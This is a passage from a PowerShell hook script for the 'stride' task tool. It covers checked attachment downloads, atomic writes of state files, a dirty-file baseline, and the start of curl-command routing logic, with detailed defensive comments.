            [Console]::Error.WriteLine(('stride: attachments {0}: a .stride, .stride/attachments or task directory is a symlink or not a directory; nothing written' -f $stem))
        }
        return
    }
    # A staging file an interrupted earlier run left is not ignored until the
    # .gitignore exists, so a later git add -A would commit it. Sweep both
    # halves' staging names on EVERY claim, attachments or none (D403):
    # regular files only (never a link), and only the exact names the two
    # halves create, as in the bash half.
    if (Test-Path -LiteralPath $adir -PathType Container) {
        foreach ($old in @(Get-ChildItem -LiteralPath $adir -Force -File -ErrorAction SilentlyContinue)) {
            if ($old.Attributes -band [System.IO.FileAttributes]::ReparsePoint) { continue }
            if ($old.Name -cmatch '\A\.gitignore\.[A-Za-z0-9]{6}\z' -or $old.Name -cmatch '\A\.stage\.[a-z0-9]{8}\.[a-z0-9]{3}\z') {
                try { [System.IO.File]::Delete($old.FullName) } catch { }
            }
        }
    }
    if ($list.Count -eq 0) {
        # No attachments: create nothing. A directory left by an EARLIER claim
        # of this task is removed, manifest first, so its manifest can never
        # describe this claim.
        Remove-AttachmentTaskDir $tdir
        return
    }

    # The plan: the five pre-download checks, in the contract's order.
    $entries = New-Object System.Collections.ArrayList
    $accepted = 0
    $acceptedBytes = [decimal]0
    $seenIds = @{}
    $seenNames = @{}
    foreach ($raw in $list) {
        $o = New-Object System.Collections.Specialized.OrderedDictionary
        if ($raw -is [System.Collections.IDictionary]) { $o = $raw }
        $sid = Get-AttachmentIdString $o['id']
        $path = $null
        $url = $o['download_url']
        if ($null -ne $tid -and ($url -is [string]) -and
            ($url -cmatch ('\A/api/tasks/' + $tid + '/attachments/[0-9]{1,20}\z'))) { $path = $url }
        # A byte_size must be written as plain digits, as in the bash half:
        # 64.0 or 64.00000000000000001 is refused in both (D403).
        $size = $null
        if ((Test-StrideJsonNumber $o['byte_size']) -and ($o['byte_size'].StrideJsonNumber -cmatch '\A[0-9]{1,20}\z')) {
            $size = Get-StrideJsonInteger $o['byte_size']
        }
        $reason = $null
        # An id, or a saved name, an accepted entry already took,
        # case-insensitively, would give two entries one local file, so it is
        # refused as unsafe_id (D403). The name matters on its own: id "a"
        # with "b-x" and id "a-b" with "x" both save as a-b-x.
        $local = $null
        if ($sid) { $local = $sid + '-' + (Get-AttachmentSafeName $o['filename']) }
        if (-not $sid -or $seenIds.ContainsKey($sid.ToLowerInvariant()) -or $seenNames.ContainsKey((Get-AttachmentNameKey $local))) { $reason = 'unsafe_id' }
        elseif ($null -eq $path) { $reason = 'unsafe_url' }
        elseif ($null -eq $size -or $size -gt $script:AttachmentFileBytes) { $reason = 'too_large' }
        elseif ($accepted -ge $script:AttachmentMaxFiles) { $reason = 'count_cap' }
        elseif (($acceptedBytes + $size) -gt $script:AttachmentTotalBytes) { $reason = 'total_cap' }
        $status = 'skipped'
        if ($null -eq $reason) {
            $status = 'pending'
            $accepted++
            $acceptedBytes += $size
            $seenIds[$sid.ToLowerInvariant()] = $true
            $seenNames[(Get-AttachmentNameKey $local)] = $true
        } else {
            $local = $null
        }
        $sha = $o['sha256']
        $e = New-Object System.Collections.Specialized.OrderedDictionary
        $e['id'] = $o['id']
        $e['filename'] = $o['filename']
        $e['local_file'] = $local
        $e['content_type'] = $o['content_type']
        $e['byte_size'] = $o['byte_size']
        $e['sha256'] = $sha
        $e['comment_id'] = $o['comment_id']
        $e['uploaded_at'] = $o['uploaded_at']
        $e['download_path'] = $path
        $e['status'] = $status
        $e['reason'] = $reason
        [void]$entries.Add([pscustomobject]@{ Entry = $e; Size = $size })
    }

    try {
        if (-not (Test-Path -LiteralPath $adir)) { New-Item -ItemType Directory -Force -Path $adir -ErrorAction Stop | Out-Null }
    } catch {
        [Console]::Error.WriteLine(('stride: attachments {0}: could not create .stride/attachments; nothing written' -f $stem))
        return
    }
    if (-not (Test-AttachmentDirOk $adir)) { return }
    # A .gitignore that is a link is removed rather than renamed onto (a move
    # onto a link to a directory would put the stage file INTO that
    # directory); one that is a directory refuses the run. The bash twin's rule.
    $gitignore = Join-Path $adir '.gitignore'
    $giItem = Get-Item -LiteralPath $gitignore -Force -ErrorAction SilentlyContinue
    if ($null -ne $giItem -and ($giItem.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
        try { [System.IO.File]::Delete($gitignore) } catch { }
        if (Get-Item -LiteralPath $gitignore -Force -ErrorAction SilentlyContinue) {
            try { [System.IO.Directory]::Delete($gitignore) } catch { }
        }
    }
    if ((Test-Path -LiteralPath $gitignore) -and -not (Test-Path -LiteralPath $gitignore -PathType Leaf)) {
        [Console]::Error.WriteLine(('stride: attachments {0}: .stride/attachments/.gitignore is not a regular file; nothing downloaded' -f $stem))
        return
    }
    # A missing .gitignore is created in place, exclusively (CreateNew), so no
    # staging file exists in the window before it; one already holding exactly
    # '*' is left alone. Only a wrong one is staged and renamed.
    $giBytes = [byte[]](42, 10)
    if (-not (Test-Path -LiteralPath $gitignore)) {
        $fs = $null
        try {
            $fs = New-Object System.IO.FileStream($gitignore, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write)
            $fs.Write($giBytes, 0, 2)
        } catch { } finally { if ($null -ne $fs) { $fs.Dispose() } }
    }
    $giOk = $false
    try {
        $giNow = Get-Item -LiteralPath $gitignore -Force -ErrorAction Stop
        if (-not ($giNow.Attributes -band [System.IO.FileAttributes]::ReparsePoint) -and -not $giNow.PSIsContainer) {
            $have = [System.IO.File]::ReadAllBytes($gitignore)
            $giOk = ($have.Length -eq 2 -and $have[0] -eq 42 -and $have[1] -eq 10)
        }
    } catch { $giOk = $false }
    if (-not $giOk -and -not (Write-AttachmentFileAtomic -Dir $adir -Dest $gitignore -Text "*`n")) {
        [Console]::Error.WriteLine(('stride: attachments {0}: could not write .stride/attachments/.gitignore; nothing downloaded' -f $stem))
        return
    }
    # A re-claim replaces the directory, the old manifest FIRST, so a reader
    # never sees a manifest naming files that are already gone.
    Remove-AttachmentTaskDir $tdir
    try {
        New-Item -ItemType Directory -Path $tdir -ErrorAction Stop | Out-Null
    } catch {
        [Console]::Error.WriteLine(('stride: attachments {0}: could not create the task directory; nothing downloaded' -f $stem))
        return
    }
    if (-not (Test-AttachmentDirOk $tdir)) { return }

    # The URL and token come from .stride_auth.md only. Plain http is allowed
    # only for a loopback API URL; anything else, or no token, fetches nothing.
    $auth = Read-HeartbeatAuth
    $api = $auth.Url
    $token = $auth.Token
    $apiOk = $false
    if ($api -cmatch '\Ahttps://.') { $apiOk = $true }
    elseif ($api -cmatch '\Ahttp://(localhost|127\.0\.0\.1|\[::1\])(:[0-9]*)?\z') { $apiOk = $true }
    if (-not $token) { $apiOk = $false }
    $budget = Get-AttachmentBudgetSeconds
    # The manifest reports the contract budget; the deadline is ALSO held
    # inside the host's 900 s PostToolUse timeout, measured from this hook's
    # start, because a hook killed mid-download loses its stdout.
    $left = 885 - [int][Math]::Floor(([DateTime]::UtcNow - $script:HookStartUtc).TotalSeconds)
    if ($left -gt $budget) { $left = $budget }
    $deadline = [DateTime]::UtcNow.AddSeconds($left)
    foreach ($item in $entries) {
        $e = $item.Entry
        if ($e['status'] -ne 'pending') { continue }
        $leftMs = [int][Math]::Floor(($deadline - [DateTime]::UtcNow).TotalMilliseconds)
        if ($leftMs -le 0) { $e['status'] = 'skipped'; $e['reason'] = 'time_budget'; $e['local_file'] = $null; continue }
        $part = Join-Path $tdir ('.part.{0}' -f ([System.IO.Path]::GetRandomFileName()))
        $reason = 'transport'
        if ($apiOk) {
            $reason = Invoke-AttachmentRequest -Url ($api + $e['download_path']) -Token $token -PartPath $part `
                -Size $item.Size -TimeoutMs $leftMs -Deadline $deadline
        }
        if ($null -eq $reason) {
            $want = $e['sha256']
            $got = ''
            try { $got = (Get-FileHash -LiteralPath $part -Algorithm SHA256 -ErrorAction Stop).Hash.ToLowerInvariant() } catch { $got = '' }
            if (-not ($want -is [string]) -or -not $got -or ($got -cne $want)) { $reason = 'sha256_mismatch' }
        }
        if ($null -eq $reason) {
            try {
                Move-Item -LiteralPath $part -Destination (Join-Path $tdir $e['local_file']) -Force -ErrorAction Stop
                $e['status'] = 'downloaded'
                continue
            } catch { $reason = 'transport' }
        }
        if (Test-Path -LiteralPath $part) { Remove-Item -LiteralPath $part -Force -ErrorAction SilentlyContinue }
        $e['status'] = 'failed'; $e['reason'] = $reason; $e['local_file'] = $null
    }

    $taskMeta = New-Object System.Collections.Specialized.OrderedDictionary
    if (Test-StrideJsonNumber $task['id']) { $taskMeta['id'] = $task['id'] } else { $taskMeta['id'] = $null }
    if ($task['identifier'] -is [string]) { $taskMeta['identifier'] = $task['identifier'] } else { $taskMeta['identifier'] = $null }
    $caps = New-Object System.Collections.Specialized.OrderedDictionary
    $caps['file_bytes'] = $script:AttachmentFileBytes
    $caps['files'] = $script:AttachmentMaxFiles
    $caps['total_bytes'] = $script:AttachmentTotalBytes
    $caps['budget_seconds'] = $budget
    $manifest = New-Object System.Collections.Specialized.OrderedDictionary
    $manifest['manifest_version'] = 1
    $manifest['task'] = $taskMeta
    $manifest['caps'] = $caps
    $manifest['attachments'] = [object[]]@($entries | ForEach-Object { $_.Entry })
    if (-not (Write-AttachmentFileAtomic -Dir $tdir -Dest (Join-Path $tdir 'manifest.json') -Text ((ConvertTo-StrideJson $manifest) + "`n"))) {
        [Console]::Error.WriteLine(('stride: attachments {0}: could not write manifest.json' -f $stem))
        return
    }
    $ok = @($entries | Where-Object { $_.Entry['status'] -eq 'downloaded' }).Count
    $sk = @($entries | Where-Object { $_.Entry['status'] -eq 'skipped' }).Count
    $fl = @($entries | Where-Object { $_.Entry['status'] -eq 'failed' }).Count
    [Console]::Error.WriteLine(('stride: attachments {0}: {1} downloaded, {2} skipped, {3} failed' -f $stem, $ok, $sk, $fl))
}

# Atomic and never fatal, copying Write-HookResult's mechanics exactly: the
# temp is staged in the DESTINATION directory so the move is a rename, a
# failure leaves no temp behind, and nothing throws. $_tmp MUST be initialised
# before the try for the strict-mode reason spelled out in Write-HookResult.
function Write-LoopState {
    param([string]$Json)
    # A move onto a DIRECTORY relocates the temp inside it instead of failing,
    # so the catch never runs: the record lands where no reader looks and the
    # temp survives indefinitely. Refuse any destination that exists and is not
    # a regular file, rather than assuming the move fails when it is unusable.
    if ((Test-Path -LiteralPath $LoopStateFile) -and
        -not (Test-Path -LiteralPath $LoopStateFile -PathType Leaf)) {
        [Console]::Error.WriteLine('stride-hook: loop-state path is not a regular file; not recording')
        return
    }
    $_tmp = $null
    try {
        $_dir = Get-StrideDir
        if (-not (Test-Path -LiteralPath $_dir)) {
            New-Item -ItemType Directory -Force -Path $_dir -ErrorAction Stop | Out-Null
        }
        $_tmp = Join-Path $_dir ("loop-state.{0}.tmp" -f ([System.IO.Path]::GetRandomFileName()))
        [System.IO.File]::WriteAllText($_tmp, $Json + "`n")
        Move-StrideStateFile -Tmp $_tmp -Dest $LoopStateFile
    } catch {
        # Swallowed — never fatal to the completion — but announced on stderr,
        # so a persistently unwritable .stride/ is visible rather than silent.
        [Console]::Error.WriteLine('stride-hook: could not write the loop state; continuing')
        if ($_tmp -and (Test-Path -LiteralPath $_tmp)) {
            Remove-Item -LiteralPath $_tmp -Force -ErrorAction SilentlyContinue
        }
    }
}

# THIS call's payload only — the mirror of the bash twin's Tier 1, and
# deliberately NOT Get-ResponsePayload, which is canonical-file-first (D118).
# .stride/.last-api-response.json survives across calls, so on a truncated 422
# that helper resolves the previous CLAIM payload — which carries both fields —
# and would record a completion that never happened (the D226 staleness shape).
# There is no ps1 twin of unwrap_tool_response, so the unwrap is inlined here,
# with the same elseif-never-fall-through rule Get-ResponsePayload documents at
# its Shape 1: a truncated stdout MUST resolve to $null, not to the wrapper.
# The RAW body of this call, before any parse — so the unparsable diagnostic can
# distinguish "no body at all" from "a body that failed to parse". Get-OwnCallPayload
# returns $null for four different reasons and only one of them is a parse failure,
# so it cannot be used to decide that question.
function Get-OwnCallRawBody {
    param([string]$InputJson)
    if (-not $InputJson) { return '' }
    try { $parsed = $InputJson | ConvertFrom-Json } catch { return '' }
    if ($null -eq $parsed) { return '' }
    if ($parsed.PSObject.Properties.Name -notcontains 'tool_response') { return '' }
    $resp = $parsed.tool_response
    if (-not $resp) { return '' }
    if ($resp -is [PSCustomObject] -and $resp.PSObject.Properties.Name -contains 'stdout') {
        return [string]$resp.stdout
    } elseif ($resp -is [string]) {
        return $resp
    }
    return ''
}

function Get-OwnCallPayload {
    param([string]$InputJson)
    if (-not $InputJson) { return $null }
    try { $parsed = $InputJson | ConvertFrom-Json } catch { return $null }
    if ($null -eq $parsed) { return $null }
    if ($parsed.PSObject.Properties.Name -notcontains 'tool_response') { return $null }
    $resp = $parsed.tool_response
    if (-not $resp) { return $null }
    if ($resp -is [PSCustomObject] -and $resp.PSObject.Properties.Name -contains 'stdout') {
        try { return ($resp.stdout | ConvertFrom-Json) } catch { return $null }
    } elseif ($resp -is [string]) {
        try { return ($resp | ConvertFrom-Json) } catch { return $null }
    } elseif ($resp -is [PSCustomObject]) {
        return $resp
    }
    return $null
}

# (W3261) Writes the SHA-256 hex of this session's id to .stride/.session-key,
# so the heartbeat path (which never reads stdin) can send the session signal.
# Only session_id is read from the hook input, which also carries the tool
# input; agent_id is never read, so a subagent keeps its parent's key. Only
# the hash is stored. Best-effort and silent.
function Write-StrideSessionKey {
    param([string]$InputJson)
    $sid = ''
    try {
        $parsed = $InputJson | ConvertFrom-Json
        if ($parsed -and $parsed.PSObject.Properties.Name -contains 'session_id') { $sid = [string]$parsed.session_id }
    } catch { $sid = '' }
    if (-not $sid) { $sid = [string]$env:CLAUDE_SESSION_ID }
    if (-not (Test-StrideSessionIdOk -Id $sid)) { return }
    $key = Get-StrideSha256Hex -Text $sid
    $dir = Get-StrideDir
    $file = Join-Path $dir '.session-key'
    if (Test-Path -LiteralPath $file -PathType Leaf) {
        $old = ''
        try { $old = ([IO.File]::ReadAllText($file) -split "`n")[0] } catch { }
        if ($old -ceq $key) { return }
    }
    $tmp = $file + '.' + [guid]::NewGuid().ToString('N')
    try {
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        [IO.File]::WriteAllText($tmp, "$key`n")
        Move-StrideStateFile -Tmp $tmp -Dest $file
    } catch {
        Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue
    }
}

# (W3261) Records the env cache's task:claim pair in .stride/.heartbeat-completed
# once a completion has succeeded, so the cache kept for after_goal sends a
# session signal rather than a task heartbeat whose 409 would print the stop
# message. The next claim writes a new claim id, so the marker stops matching.
function Write-CompletedClaim {
    param($Payload)
    $c = Read-HeartbeatCache
    if ($c.TaskId -notmatch '^[0-9]{1,18}\z' -or $c.ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $id = ''
    try { $id = [string]$Payload.data.id } catch { $id = '' }
    if ($id -cne $c.TaskId) { return }
    $dir = Get-StrideDir
    $file = Join-Path $dir '.heartbeat-completed'
    $tmp = $file + '.' + [guid]::NewGuid().ToString('N')
    try {
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        [IO.File]::WriteAllText($tmp, ($c.TaskId + ':' + $c.ClaimId + "`n"))
        Move-StrideStateFile -Tmp $tmp -Dest $file
    } catch {
        Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue
    }
    # (W3378) After the marker, so a waiting-signal worker still running is
    # stopped by its gate. No end is sent: completing the task ends the wait.
    $waitPair = $c.TaskId + '.' + $c.ClaimId
    try {
        Remove-StrideUserWaitRecords -Dir $dir -Prefix ('.user-wait.' + $waitPair + '.')
        Remove-Item -Force -LiteralPath (Join-Path $dir ('.user-wait-on.' + $waitPair)) -ErrorAction SilentlyContinue
    } catch { }
}

# Self-gates on before_review — the hook that fires AFTER a /complete succeeds.
# Never writes to the stdout stream: this script emits exactly one JSON
# document, so any diagnostic would corrupt it.
# Kept in step with the shell half: W2176 added the absent-body announcement to
# both halves in the same change. The shell twin is
# record_loop_state_for_completion in hooks/stride-hook.sh; the two emit the same
# two messages on the same stream for the same three conditions.
function Write-LoopStateForCompletion {
    param([string]$InputJson, $ResponsePayload)

    if ($HookName -cne 'before_review') { return }

    $src = $null
    $own = Get-OwnCallPayload -InputJson $InputJson
    if (Test-LoopStatePayloadOk -Payload $own) {
        $src = $own
    } elseif (Test-LoopStatePayloadOk -Payload $ResponsePayload) {
        # Tier 2 — the harness truncated a large SUCCESS, so this call's own
        # stdout will not parse. Fall back to the canonical snapshot, but only
        # when it demonstrably belongs to THIS completion: `hooks` is an array
        # (a claim carries singular `hook`) and its task id equals the id this
        # command routed on. Both guards must hold, or the D226 staleness walks
        # back in through the fallback.
        #
        # WHY THE SNAPSHOT HOLDS THIS COMPLETION AND NOT THE LAST CLAIM — state
        # it, because omitting it has already led two readers to opposite wrong
        # conclusions: one that this block is unreachable dead weight, the
        # other that the "saved to" persisted-output branch covers the case
        # instead. Neither is right, and an earlier version of this comment
        # overstated the reason — which is what kept the guard's gap from
        # being noticed, since the code appeared to say it was handled.
        #
        # WHAT IS FALSE: that the W2131 guard REQUIRES the tee. It does not. It
        # refuses only the shapes that take the body off stdout —
        # `-o`/`--output`/`-O`, a transformer pipe, and (W2174/W2175) a shell
        # stdout redirect. A bare completion curl with no tee is permitted.
        #
        # WHAT IS TRUE: this branch is reached only on a harness-truncated
        # large success, and Save-CanonicalResponse declines to write a payload
        # that does not parse, so it does NOT refresh the snapshot on this very
        # path. With a tee the snapshot is this response; without one it still
        # holds the PREVIOUS call's payload. The tee is load-bearing for the
        # truncation fallback even though nothing enforces it.
        #
        # SO TIER 2'S SAFETY RESTS ON THE TWO GUARDS ABOVE, not on the tee:
        # they refuse a snapshot that cannot be shown to belong to this
        # completion. On D306 the completion used a redirect, the snapshot
        # still held the CLAIM, and Tier 2 correctly declined it. The tee
        # governs whether Tier 2 can help; the guards govern whether it can be
        # wrong.
        #
        # (The "saved to" branch cannot substitute: Read-CanonicalResponse runs
        # FIRST inside Get-ResponsePayload, so a non-empty snapshot preempts
        # it.) Tier 2 is the only path that records anything on a
        # harness-truncated large success.
        $routeId = ''
        if ($StrideRoute -and $StrideRoute.PSObject.Properties.Name -contains 'TaskId') {
            $routeId = [string]$StrideRoute.TaskId
        }
        $hasHooksArray = ($ResponsePayload.PSObject.Properties.Name -contains 'hooks') -and
                         ($ResponsePayload.hooks -is [System.Collections.IEnumerable]) -and
                         ($ResponsePayload.hooks -isnot [string])
        $idMatches = $false
        if ($ResponsePayload.data.PSObject.Properties.Name -contains 'id') {
            $idMatches = ([string]$ResponsePayload.data.id -ceq $routeId)
        }
        if ($routeId -and $hasHooksArray -and $idMatches) { $src = $ResponsePayload }
    }
    # (W3261) A successful completion: this claim is no longer held.
    if ($null -ne $src) { try { Write-CompletedClaim -Payload $src } catch { } }
    if ($null -eq $src) {
        # A 422 legitimately records nothing, and announcing every failed
        # completion would be noise. An UNPARSABLE body is the different case:
        # the completion may well have succeeded server-side and the evidence
        # is simply lost, indistinguishable from "nothing to record" unless
        # said.
        #
        # Decided by an actual PARSE, never by `$null -eq $own`: that would be
        # true for four distinct reasons — no input, no tool_response, an empty
        # tool_response, an unrecognised shape — of which only one is a parse
        # failure, so an ABSENT body would be announced as one that failed to
        # parse. A body of `false` or `null` parses fine and stays quiet, which
        # is what the bash twin's `jq empty` also does.
        #
        # A THIRD case, and the one this branch used to pass over in silence: no
        # body at all. That is not the 422 excused above -- a 422 arrives WITH a
        # well-formed error body, which parses, records nothing, and correctly
        # says nothing. An absent body means the response never reached this
        # hook, so nothing could be recorded, and the Stop gate reads the missing
        # file as "nothing to gate on" and PERMITS the stop. A session can then
        # end with claimable work still in Ready and nothing saying why.
        #
        # An empty string is falsy here, so an ABSENT tool_response and an
        # EMPTY-BUT-PRESENT one reach the same announcement -- deliberately, and
        # exactly as the shell twin does. They are one condition by two routes:
        # no body arrived, no loop state exists, one fix.
        $rawOwn = Get-OwnCallRawBody -InputJson $InputJson
        if ($rawOwn) {
            $ownParsed = $true
            try { $null = $rawOwn | ConvertFrom-Json } catch { $ownParsed = $false }
            if (-not $ownParsed) {
                [Console]::Error.WriteLine('stride-hook: completion response was unparsable; no loop state recorded')
            }
        } else {
            [Console]::Error.WriteLine('stride-hook: no completion response reached this hook, so no loop state was recorded and the Stop gate cannot see this completion. Send the completion curl with its stdout intact: curl ... | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"')
        }
        return
    }

    $ident = ConvertTo-LoopStateValue -Value ([string]$src.data.identifier)
    if (-not (Test-LoopStateSafe -Value $ident)) { return }
    # (W3280) A needs_review task waits in Review still held, so its
    # before_review section reports outcomes; a no-review task is Done.
    if (($src.data.needs_review -is [bool]) -and $src.data.needs_review) {
        $script:StrideReviewHeldTid = [string]$src.data.id
    }

    # The session id is the ONLY field read out of the hook input, which also
    # carries the Bearer token in tool_input.command — never widen this read.
    $sid = ''
    try {
        $parsed = $InputJson | ConvertFrom-Json
        if ($parsed -and $parsed.PSObject.Properties.Name -contains 'session_id') {
            $sid = [string]$parsed.session_id
        }
    } catch { $sid = '' }
    if (-not $sid) { $sid = [string]$env:CLAUDE_SESSION_ID }
    $sid = ConvertTo-LoopStateValue -Value $sid
    if (-not (Test-LoopStateSafe -Value $sid)) { $sid = 'unknown' }

    $obj = [ordered]@{
        identifier   = $ident
        needs_review = [bool]$src.data.needs_review
        completed_at = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        session_id   = $sid
    }
    try {
        $json = $obj | ConvertTo-Json -Compress -Depth 4
    } catch {
        return
    }
    Write-LoopState -Json $json
}

# (W1453) Keys exported with an empty value. .NET's SetEnvironmentVariable
# DELETES a Process env var when handed '', so the defined-but-empty contract
# (hook-execution.md: omitted keys export as empty strings, preventing
# ${VAR?} / set -u aborts in user commands) cannot be represented in the
# process env block alone. Invoke-StrideSection re-adds these keys as
# KEY='' entries on each section child's environment.
$StrideEmptyEnvKeys = @()

# (W1457) Record the claim-time dirty baseline: every path already modified
# (vs the fresh TASK_BASE_REF) or untracked at claim time, with its current
# blob hash, one "<hash> <path>" line each. The upload filter consults this
# to exclude pre-existing unrelated edits from completion snapshots unless
# the file changed again after claim (hash differs -> included). Persisted
# on disk (claim and completion can happen in different sessions), cleaned
# up with the other hook artifacts. Best-effort: failure leaves an absent
# baseline, which the filter treats as "no exclusion".
function Write-DirtyBaseline {
    param([string]$BaseRef)
    $blFile = Join-Path $ProjectDir '.stride-dirty-baseline'
    Remove-Item -Force $blFile -ErrorAction SilentlyContinue
    if (-not $BaseRef) { return }
    try {
        # (D286) -z on BOTH listings, matching Build-ChangedFilesSnapshot and the
        # bash twin's record_dirty_baseline. Without it git returns the
        # octal-escaped display spelling for any path holding a byte >= 0x80
        # (core.quotePath, default true), so the baseline was keyed on a spelling
        # the snapshot never produces — it lists with -z and records the RAW
        # path. The two could never match for a non-ASCII path, which made the
        # W1457 pre-existing-edit filter silently INERT for exactly those files,
        # on Windows only. The failure direction is over-report, which is why
        # nothing broke loudly; it was still a divergence between the executors,
        # and D278 fixed the bash half while this one was left behind.
        #
        # The quoted spelling also defeated the hash, and the sentinel it
        # produced is 'absent', NOT 'unhashable' — the quoted path fails the
        # Test-Path below, so git hash-object is never reached.
        #
        # The hash column is not, however, what decided the outcome pre-fix, and
        # an earlier version of this comment claimed it was. The baseline was
        # KEYED on the quoted spelling including its surrounding double quotes
        # (`absent "\303\251clair.txt"` is the whole line, measured), so the
        # filter's lookup against the raw capture path missed and the entry was
        # never found at all. The path was then included by the no-baseline-entry
        # default, not by a hash comparison that failed — the hash column was
        # never consulted. Same outcome, different mechanism, and the mechanism
        # is the part a reader would act on.
        #
        # Two different correct patterns, because the two git reads differ:
        # `diff` goes through Invoke-GitCapture's byte-exact --output file read,
        # while `ls-files` has no --output and must pin [Console]::OutputEncoding
        # for the duration of the call. That asymmetry is not stylistic — see the
        # long note above the ls-files call in Build-ChangedFilesSnapshot.
        #
        # ONE NEW DEPENDENCY, recorded rather than worked around: routing the
        # tracked listing through Invoke-GitCapture makes this function depend on
        # $ProjectDir/.stride being creatable, because that helper reports a
        # failure rather than falling back to system temp. Where it is not, the
        # ps1 baseline loses its TRACKED half while the bash twin, which shells
        # out directly, keeps it — a small asymmetry in the pair this change
        # exists to keep in step. The direction is over-report, and the
        # completion-side snapshot degrades the same way under the same
        # conditions, so the practical impact is close to nil.
        $tracked = @(Split-NulList (Get-GitDiffBody -GitArgs @('diff', '--name-only', '-z', $BaseRef)))
        $prevOutEnc = [Console]::OutputEncoding
        $untrackedRaw = ''
        try {
            try { [Console]::OutputEncoding = New-Object System.Text.UTF8Encoding($false) } catch { }
            $untrackedRaw = (& git -C $ProjectDir ls-files -z --others --exclude-standard 2>$null | Out-String)
            if ($LASTEXITCODE -ne 0) { $untrackedRaw = '' }
        } finally {
            try { [Console]::OutputEncoding = $prevOutEnc } catch { }
        }
        # TrimEnd the newline Out-String appends, or the trailing NUL is followed
        # by a bare CRLF that Split-NulList emits as a phantom entry — the same
        # trap the snapshot's own ls-files read documents.
        $untracked = @(Split-NulList ($untrackedRaw.TrimEnd("`r", "`n")))
        $paths = @(($tracked + $untracked) | Where-Object { $_ } | Select-Object -Unique)
        if ($paths.Count -eq 0) { return }
        $lines = @()
        foreach ($p in $paths) {
            $full = Join-Path $ProjectDir $p
            if (Test-Path -LiteralPath $full -PathType Leaf) {
                $h = (& git -C $ProjectDir hash-object -- $p 2>$null | Out-String).Trim()
                if ($LASTEXITCODE -ne 0 -or -not $h) { $h = 'unhashable' }
            } else {
                $h = 'absent'
            }
            $lines += "$h $p"
        }
        $null = Write-StrideStateFile -Dest $blFile -Text (($lines -join "`n") + "`n")
    } catch {
        # Best-effort — an absent baseline just means no exclusion.
    }
}

# (W1457) Load the dirty baseline as a path->hash map; $null when absent.
function Read-DirtyBaseline {
    $blFile = Join-Path $ProjectDir '.stride-dirty-baseline'
    if (-not (Test-Path -LiteralPath $blFile -PathType Leaf)) { return $null }
    $map = @{}
    try {
        foreach ($line in Get-Content -Path $blFile -Encoding UTF8) {
            if ($line -match '^(\S+) (.+)$') { $map[$Matches[2]] = $Matches[1] }
        }
    } catch {
        return $null
    }
    if ($map.Count -eq 0) { return $null }
    return $map
}

# (D118) Read the canonical API-response snapshot. Returns the parsed object
# when the file exists and holds valid JSON, else $null so callers fall back to
# the tool_response parse. Defined ahead of the claim env-cache block and
# Get-ResponsePayload so both can prefer the file. Best-effort fast path — the
# reliability guarantee is D119's hook-initiated fresh call.
function Read-CanonicalResponse {
    if (-not $ResponseFile) { return $null }
    if (-not (Test-Path -LiteralPath $ResponseFile -PathType Leaf)) { return $null }
    $content = $null
    try { $content = Get-Content -LiteralPath $ResponseFile -Raw -ErrorAction Stop } catch { return $null }
    if (-not $content) { return $null }
    try { return ($content | ConvertFrom-Json) } catch { return $null }
}

# (W1609) Capture THIS call's API response to the canonical file so the file-
# first resolver and the claim env-cache refresh read the CURRENT call's data
# rather than a stale prior-call file. Only complete, valid JSON is written — a
# truncated stdout leaves any out-of-band copy intact so a value written by a
# curl passthrough (or a later phase) survives. Best-effort; never throws.
function Save-CanonicalResponse {
    param([string]$InputJson)
    if (-not $ResponseFile) { return }
    if (-not $InputJson) { return }
    $parsed = $null
    try { $parsed = $InputJson | ConvertFrom-Json } catch { return }
    if ($null -eq $parsed) { return }
    if ($parsed.PSObject.Properties.Name -notcontains 'tool_response') { return }
    $resp = $parsed.tool_response
    if (-not $resp) { return }

    $payloadStr = $null
    if ($resp -is [PSCustomObject] -and $resp.PSObject.Properties.Name -contains 'stdout') {
        $payloadStr = [string]$resp.stdout
    } elseif ($resp -is [string]) {
        $payloadStr = $resp
    } elseif ($resp -is [PSCustomObject]) {
        try { $payloadStr = ($resp | ConvertTo-Json -Depth 100 -Compress) } catch { return }
    }
    if (-not $payloadStr) { return }
    # A truncated blob must never overwrite a good file — only persist valid JSON.
    try { $null = $payloadStr | ConvertFrom-Json } catch { return }

    # Best-effort — an unwritten file just falls back to the stdout parse.
    $null = Write-StrideStateFile -Dest $ResponseFile -Text $payloadStr
}

# --- Bash-command routing (D220) ---
# Decision-identical mirror of stride-hook.sh's stride_route_command and its
# _stride_* helpers. THE COMMAND TEXT IS UNTRUSTED ROUTING INPUT: a changed_files
# PUT carries a raw code diff, and a heredoc writing documentation can contain
# the completion curl verbatim, so containment is not evidence of issuance.
# Requires (1) curl/wget in command position outside quotes and heredoc bodies,
# (2) the endpoint as the TAIL of a URL in an ARGUMENT position, (3) a method
# consistent with the endpoint. Fails closed: anything unparseable routes
# nowhere, because running the wrong section runs real git state changes while
# running none only misses a gate.
# THESE TWO FILES MUST STAY IN LOCKSTEP — see hooks/stride-hook.sh.

$script:StrideQuoteState = ''
$script:StrideQuoteRest  = ''

# Advance the quote state ('' | sq | dq) across $Text. With -StopWhenClosed,
# stop as soon as the state returns to '' and leave the remainder in
# $script:StrideQuoteRest.
#
# Backslash escapes ARE modelled, and must be: outside single quotes a backslash
# escapes the next character, so a JSON payload's \" does NOT close the enclosing
# double quote. Ignoring that flips the tracker OUT of quoting on an odd number
# of \" and lets payload text be scanned as syntax — a FAIL-OPEN bug.
function Update-StrideQuoteState {
    param([string]$Text, [switch]$StopWhenClosed)
    $script:StrideQuoteRest = ''
    if ($Text.IndexOf("'") -lt 0 -and $Text.IndexOf('"') -lt 0 -and $Text.IndexOf('\') -lt 0) { return }
    # Index of the character most recently consumed AS an escape. The aq test
    # below must not treat an escaped `\$` as introducing ANSI-C quoting — bash
    # reads `\$'a\'b` as a literal dollar followed by a PLAIN single-quoted
    # string, so the `\'` closes it. The sh mirror gets this right for free
    # because it consumes the escaped character before testing the prefix.
    $escapedAt = -1
    for ($i = 0; $i -lt $Text.Length; $i++) {
        $c = $Text[$i]
        if ($c -eq '\') {
